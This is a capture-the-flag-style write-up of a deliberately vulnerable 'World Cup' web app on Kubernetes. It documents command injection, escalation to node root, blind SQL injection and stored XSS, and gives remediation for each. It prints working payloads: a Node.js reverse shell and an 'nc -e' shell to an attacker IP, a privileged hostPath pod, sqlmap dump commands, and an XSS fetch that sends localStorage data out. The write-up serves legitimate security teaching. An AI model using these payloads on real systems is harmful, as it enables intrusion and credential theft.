# Security Writeup: World Cup Vulnerable Lab

This document details the security vulnerabilities identified, exploited, and remediated within the **World Cup Vulnerable Lab** web application and its underlying Kubernetes deployment environment.

---

## Table of Contents
1. [Remote Code Execution (RCE) & K8s Privilege Escalation](#1-rce-remote-code-execution--k8s-privilege-escalation)
   - [Discovery](#discovery)
   - [Parameter Fuzzing](#parameter-fuzzing)
   - [Exploitation & Reverse Shell](#exploitation--reverse-shell)
   - [Vulnerable Code Analysis](#vulnerable-code-analysis)
   - [Privilege Escalation in Kubernetes](#privilege-escalation-in-kubernetes)
   - [Kubernetes RBAC Remediation & Token Hardening](#kubernetes-rbac-remediation--token-hardening)
2. [SQL Injection (SQLi)](#2-sql-injection-sqli)
   - [Discovery](#discovery-1)
   - [Time-Based Injection Verification](#time-based-injection-verification)
   - [Automated Exploitation with SQLMap](#automated-exploitation-with-sqlmap)
   - [Vulnerable Code Analysis](#vulnerable-code-analysis-1)
   - [Remediation & Defense-in-Depth](#remediation--defense-in-depth)
3. [Cross-Site Scripting (XSS)](#3-cross-site-scripting-xss)
   - [Discovery & Execution](#discovery--execution)
   - [Data Exfiltration via LocalStorage](#data-exfiltration-via-localstorage)
   - [Vulnerable Code Analysis](#vulnerable-code-analysis-2)
   - [Remediation](#remediation)

---

## 1. RCE (Remote Code Execution) & K8s Privilege Escalation

### Discovery
First, basic directory discovery was conducted using `gobuster` against the API endpoint, identifying the existence of the `/health` endpoint.

![Gobuster Discovery](docs/images/01_rce_gobuster.png)

Inspecting the endpoint reveals that it returns a JSON response containing database connectivity status, uptime, and system status:

![Health Endpoint Response](docs/images/02_rce_curl_health.png)

```json
{
  "status": "UP",
  "timestamp": "2026-07-30T16:40:53.816Z",
  "uptime": 1418.350860132,
  "database": "UP"
}
```

### Parameter Fuzzing
Because the `uptime` value in the JSON changes dynamically between requests, the overall response content-length fluctuates per request. This makes standard size-based filtering ineffective during parameter fuzzing.

To bypass this, parameter fuzzing was configured to filter out responses ending with `"database":"UP"`, detecting when a new key was added to the returned JSON object. Fuzzing with `ffuf` successfully discovered an unadvertised query parameter: `host`.

![Parameter Fuzzing with ffuf](docs/images/03_rce_ffuf_parameter_fuzzing.png)

Testing the `host` parameter confirms that the backend executes a ping command against the provided address and includes the ping output in the response JSON:

![Ping Diagnostics Data](docs/images/04_rce_ping_diagnostics.png)

```json
{
  "status": "UP",
  "timestamp": "2026-07-30T16:51:47.229Z",
  "uptime": 2071.764311554,
  "database": "UP",
  "diagnostics": "PING 127.0.0.1 (127.0.0.1): 56 data bytes\n64 bytes from 127.0.0.1: seq=0 ttl=64..."
}
```

### Exploitation & Reverse Shell
Because user input passed to `host` is executed without prior sanitization, command injection is possible. We construct a payload using Node.js to spawn an interactive `/bin/sh` shell back to our attacker machine:

![Curl Payload Execution](docs/images/05_rce_curl_payload.png)

Command executed:
```bash
curl -G "https://world-cup-tracker/api/health" \
  --data-urlencode "host=127.0.0.1;node -e \"const net=require('net');const s=new net.Socket();s.connect(4444,'192.168.1.125',()=>{const {spawn}=require('child_process');const sh=spawn('/bin/sh',['-i']);s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s);})\""
```

Listening with `nc -lvnp 4444` on the attacker machine receives the incoming connection, providing interactive shell access inside the backend container:

![Netcat Reverse Shell](docs/images/06_rce_netcat_container_shell.png)

### Vulnerable Code Analysis
The vulnerability stems from directly interpolating the untrusted `host` parameter into system execution commands without sanitization:

![Vulnerable RCE Code](docs/images/07_rce_vulnerable_code.png)

```typescript
if (host) {
  result.diagnostics = await new Promise<string>((resolve) => {
    exec(`ping -c 2 ${host}`, (err, stdout, stderr) => {
      resolve(stdout || stderr || String(err));
    });
  });
}
```

#### Correction & Remediation
1. **Eliminate Unsanitized Execution**: Avoid `child_process.exec` with string interpolation. If system ping functionality is required, validate the input strictly against an IP/hostname regex or use `execFile` / `spawn` without invoking a shell.
2. **Access Control**: Restrict utility/diagnostic parameters on endpoints like `/health` so they are accessible only to authenticated administrator users.

---

### Privilege Escalation in Kubernetes

Once shell access was obtained inside the container, the next objective was to evaluate the blast radius within the host cluster.

First, checking the filesystem confirmed that a Kubernetes ServiceAccount token was automatically mounted:

![Kubernetes Token Mounted](docs/images/08_rce_k8s_token.png)

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

Downloading `kubectl` and inspecting the RBAC permissions granted to this ServiceAccount revealed excessive cluster permissions (`*.*` on all resources and verbs):

![Kubectl Auth Can-I List](docs/images/09_rce_kubectl_can_i.png)

```bash
/tmp/kubectl auth can-i --list
```

The target goal was reading `/root/flag.txt` located on the underlying node/host filesystem:

![Host Flag File Check](docs/images/10_rce_host_flag_ls.png)

Because the ServiceAccount possesses pod creation permissions, a privileged pod manifest was deployed to mount the host root directory (`/`) into `/host` within a new container:

![Kubectl Run Host Mount Pod Manifest](docs/images/11_rce_kubectl_pod_manifest.png)

Manifest command:
```bash
/tmp/kubectl run read-host --image=alpine --restart=Never --overrides='
{
  "spec": {
    "hostPID": true,
    "hostNetwork": true,
    "containers": [
      {
        "name": "read-host",
        "image": "alpine",
        "command": ["/bin/sh", "-c"],
        "args": ["nc 192.168.1.125 4444 -e /bin/sh"],
        "securityContext": { "privileged": true },
        "volumeMounts": [{ "mountPath": "/host", "name": "host-root" }]
      }
    ],
    "volumes": [{ "name": "host-root", "hostPath": { "path": "/" } }]
  }
}'
```

Catching the reverse shell on the attacker listener yielded root privileges on the underlying host node, allowing full access to host files including `/host/root/flag.txt`:

![Root Access and Host Flag Read](docs/images/12_rce_host_root_shell_flag.png)

---

### Kubernetes RBAC Remediation & Token Hardening

To mitigate this container-to-cluster escalation vector, defense-in-depth measures were implemented at the Kubernetes configuration level:

1. **Dedicated ServiceAccount & Disabling Automatic Token Mount**:
   A dedicated ServiceAccount (`backend-sa`) was defined for the backend deployment, and `automountServiceAccountToken` was explicitly set to `false`. This prevents Kubernetes from automatically mounting API tokens into the pod filesystem when API access is not required by the application logic.

![RBAC ServiceAccount Definition](docs/images/12b_rce_k8s_rbac_serviceaccount.png)
![Deployment Token Hardening](docs/images/12c_rce_k8s_rbac_deployment.png)

```yaml
# k8s/rbac.yaml
apiVersion: v1
kind: ServiceAccount
metadata:
  name: backend-sa
  namespace: world-cup

# k8s/backend.yaml
spec:
  template:
    spec:
      serviceAccountName: backend-sa
      automountServiceAccountToken: false
```

2. **Verification of Remediation**:
   Re-running the RCE payload inside the compromised container confirms that:
   - The token file `/var/run/secrets/kubernetes.io/serviceaccount/token` no longer exists.
   - Any attempt by `kubectl` to query the API server is refused (`The connection to the server localhost:8080 was refused`), completely neutralizing the cluster escalation vector even if an RCE vulnerability exists in the application code.

![RBAC Remediation Verification](docs/images/12d_rce_k8s_rbac_verification.png)

```bash
/usr/src/app # cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat: can't open '/var/run/secrets/kubernetes.io/serviceaccount/token': No such file or directory
/usr/src/app # /tmp/kubectl auth can-i --list
The connection to the server localhost:8080 was refused - did you specify the right host or port?
```

---

## 2. SQL Injection (SQLi)

### Discovery
The application features a column ordering control on the Teams page UI:

![Teams UI Ordering Control](docs/images/13_sqli_teams_ui.png)

Capturing the ordering request in BurpSuite reveals that the backend accepts an `orderBy` query parameter with the target column name:

![BurpSuite Request with OrderBy](docs/images/14_sqli_burp_orderby_request.png)

### Time-Based Injection Verification
Injecting time-delay payloads like `orderBy=(SELECT SLEEP(X))` into the parameter causes a measurable delay proportional to the number of teams returned ($N_{\text{teams}} \times X_{\text{sleep}}$), confirming time-based blind SQL injection:

![BurpSuite Response Timing](docs/images/15_sqli_burp_sleep_timing.png)

| Payload | Status | Length | Response Time (ms) |
|---|---|---|---|
| `orderBy=name&orderDir=asc` | 200 | 8207 | 8 ms |
| `orderBy=(SELECT+SLEEP(0.1))&orderDir=desc` | 200 | 8207 | 3509 ms |
| `orderBy=(SELECT+SLEEP(0.2))&orderDir=asc` | 200 | 8207 | 6992 ms |

### Automated Exploitation with SQLMap
Automated verification using `sqlmap` confirmed boolean-based and time-based blind SQL injection:

![SQLMap Command](docs/images/16_sqli_sqlmap_command.png)
![SQLMap Detection Output](docs/images/17_sqli_sqlmap_detection.png)

```bash
sqlmap -u "http://world-cup-tracker/api/teams?orderBy=id" -p orderBy --dbms=mysql --batch
```

Using `sqlmap`, the `USERS` table was dumped, revealing hashed password credentials:

![SQLMap Dump Command](docs/images/18_sqli_sqlmap_dump_command.png)
![SQLMap Dumped Users Table](docs/images/19_sqli_sqlmap_dump_users.png)

```bash
sqlmap -u "http://world-cup-tracker/api/teams?orderBy=id" -p orderBy --dbms=mysql --batch -D world-cup -T USERS --dump
```

The extracted bcrypt password hashes can subsequently be targeted for offline password cracking using tools like `john` or `hashcat`.

### Vulnerable Code Analysis
The vulnerability exists because user input from `req.query.orderBy` is directly concatenated into the raw SQL `ORDER BY` string without sanitization:

![Vulnerable Teams Service Code](docs/images/20_sqli_vulnerable_service_code.png)
![Vulnerable Teams Schema Code](docs/images/21_sqli_vulnerable_schema_code.png)

```typescript
// Vulnerable query construction
if (orderBy) {
  sql += ` ORDER BY ${orderBy} ${dir}`;
}
```

Furthermore, the Zod validation schema accepted arbitrary strings for `orderBy` (`orderBy: z.string().optional()`), failing to enforce column allowlists.

### Remediation & Defense-in-Depth

#### 1. Schema Validation (Allowlisting)
Constrain accepted `orderBy` values to a strict enum of valid column names:

![Corrected Schema Enum](docs/images/22_sqli_corrected_schema_code.png)

```typescript
export const GetTeamsSchema = z.object({
  query: z.object({
    name: z.string().optional(),
    orderBy: z.enum([
      "id",
      "name",
      "founded",
      "mainStadium",
      "mainStadiumCity",
      "groupId",
      "worldCupsWon",
      "continentCupsWon",
      "continentCupName",
    ]).optional(),
    orderDir: z.enum(["asc", "desc", "ASC", "DESC"]).optional(),
  }).strict(),
});
```

#### 2. ORM Parameterization & Safe Querying
Utilize TypeORM's built-in query abstractions (`FindManyOptions` or `QueryBuilder` with parameter binding) rather than raw string concatenation:

![Corrected Service ORM Query](docs/images/23_sqli_corrected_service_code.png)

```typescript
if (orderBy) {
  const dir = orderDir?.toUpperCase() === "DESC" ? "DESC" : "ASC";
  findOptions.order = {
    [orderBy]: dir,
  };
}
return this.teamRepository.find(findOptions);
```

#### 3. Rate Limiting Defense
Implementing rate limiting middleware slows down automated scanning tools like `sqlmap`:

![Rate Limiter Middleware](docs/images/24_sqli_ratelimit_code.png)

```typescript
app.use(
  rateLimit({
    windowMs: 15 * 60 * 1000,
    max: 100,
    standardHeaders: true,
    legacyHeaders: false,
  }),
);
```

---

## 3. Cross-Site Scripting (XSS)

### Discovery & Execution
The application provides a comments section on match result pages. Observing that basic text formatting was supported, malicious HTML elements were tested in the comment field:

`<img src="http://invalid/x" onerror="alert('XSS')"/>`

![XSS Comment Payload Input](docs/images/25_xss_comment_payload_input.png)

Submitting the comment triggers an alert box in the browser context, verifying Stored Cross-Site Scripting:

![XSS Browser Alert](docs/images/26_xss_browser_alert.png)

### Data Exfiltration via LocalStorage
To demonstrate impact beyond basic alert popups, client-side data stored in `localStorage` was targeted:

![LocalStorage Inspection](docs/images/27_xss_localstorage_inspection.png)

A payload was submitted to read sensitive values from `localStorage` and transmit them to an external HTTP listener:

![XSS Exfiltration Comment](docs/images/28_xss_exfiltration_comment.png)

Payload:
`<img src="x" onerror="const value=window.localStorage.sensitiveValue; fetch('http://192.168.1.125:8000?value=' + encodeURIComponent(value))">`

The attacker's Python HTTP server (`python3 -m http.server 8000`) logged the incoming exfiltrated data upon page load:

![Python Listener Received Data](docs/images/29_xss_python_listener_received.png)

### Vulnerable Code Analysis
In the Angular frontend, Angular's default HTML sanitization was explicitly bypassed using `DomSanitizer.bypassSecurityTrustHtml`:

![Angular getSafeHtml Code](docs/images/30_xss_angular_getsafehtml_code.png)
![Angular innerHTML Template Code](docs/images/31_xss_angular_innerhtml_template.png)

```typescript
// Component method bypassing sanitization
protected getSafeHtml(content: string): SafeHtml {
  return this.sanitizer.bypassSecurityTrustHtml(content);
}
```

```html
<!-- Template rendering unsanitized HTML directly -->
<p class="..." [innerHTML]="getSafeHtml(comment.content)"></p>
```

### Remediation
1. **Do Not Bypass Sanitization**: Avoid calling `bypassSecurityTrustHtml` on untrusted user-supplied content.
2. **Use Standard Text Binding**: Use standard Angular text interpolation (`{{ comment.content }}`) which automatically HTML-encodes rendered values.
3. **Use Sanitization Libraries**: If rich text formatting is required, pass user input through a strict HTML sanitizer (such as DOMPurify) before rendering.
4. **Secure Cookie Storage**: Store sensitive session tokens inside `HttpOnly` cookies rather than `localStorage` so client-side scripts cannot read them directly via JavaScript.
